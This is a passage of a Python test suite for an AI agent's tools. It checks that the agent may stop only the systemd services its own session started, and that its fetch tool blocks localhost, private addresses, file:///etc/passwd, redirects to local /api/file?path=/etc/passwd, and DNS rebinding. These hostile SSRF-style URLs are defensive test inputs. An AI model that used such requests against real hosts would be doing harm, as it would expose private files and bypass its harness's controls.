        self._temp_registry()
        sid = self.s.id
        tools.record_unit_starts("systemctl --user restart opencode-service", sid)
        self.assertFalse(tools.service_stop_authorized("systemctl --user stop opencode-service", sid))

    def test_unit_glob_stop_not_authorized(self):
        self._temp_registry()
        sid = self.s.id
        tools.record_unit_starts("systemctl --user start kg-a kg-b", sid)
        self.assertFalse(tools.service_stop_authorized("systemctl --user stop 'kg-*'", sid))

    def test_service_stop_gate_runs_without_approval(self):
        self._temp_registry()
        sid = self.s.id
        tools.record_unit_starts("systemctl --user start kg-gate-demo", sid)
        text, err = tools.run(self.ctx, "bash", {
            "command": "systemctl --user stop kg-gate-demo.service"
        })
        self.assertNotIn("The user denied this command", text)
        self.assertTrue(err or "kg-gate-demo" in text or "bus" in text.lower())

    def test_fetch_cannot_reach_this_pc(self):
        """fetch must not reach this PC's own glance server (its /api/file hands out any file)."""
        secret = pathlib.Path(self.tmp.name, "secret.txt")
        secret.write_text("TOP-SECRET")

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                body = secret.read_bytes()
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            for url in ("http://127.0.0.1:%d/api/file?path=%s" % (port, secret),
                        "http://localhost:%d/api/file?path=%s" % (port, secret),
                        "http://[::1]:%d/" % port,
                        "http://100.100.1.18:18081/v1/models",
                        "http://192.168.1.1/",
                        "http://user@127.0.0.1:%d/" % port,
                        "file:///etc/passwd",
                        "notaurl"):
                text, err = tools.run(self.ctx, "fetch", {"url": url})
                self.assertTrue(err, url)
                self.assertNotIn("TOP-SECRET", text)
        finally:
            server.shutdown()
            server.server_close()

    def test_fetch_cannot_be_redirected_onto_this_pc(self):
        """A public page that redirects to 127.0.0.1 must not become a way around the local-host refusal."""
        handler = tools._NoLocalRedirects()
        req = urllib.request.Request("https://example.com/")
        with self.assertRaises(tools.ToolError):
            handler.redirect_request(req, None, 302, "Found", {}, "http://127.0.0.1:47740/api/file?path=/etc/passwd")
        with self.assertRaises(tools.ToolError):
            handler.redirect_request(req, None, 302, "Found", {}, "http://10.0.0.1/")

    def test_fetch_refuses_a_connecting_peer_that_is_this_pc(self):
        """DNS rebinding: a name that only resolves to this PC when connecting is refused at connect time."""
        sock = type("Sock", (), {"getpeername": lambda self: ("127.0.0.1", 80)})()
        with self.assertRaises(tools.ToolError):
            tools._check_peer(sock)

        class PublicSock:
            def getpeername(self):
                return ("93.184.216.34", 80)

        tools._check_peer(PublicSock())


if __name__ == "__main__":
    unittest.main()
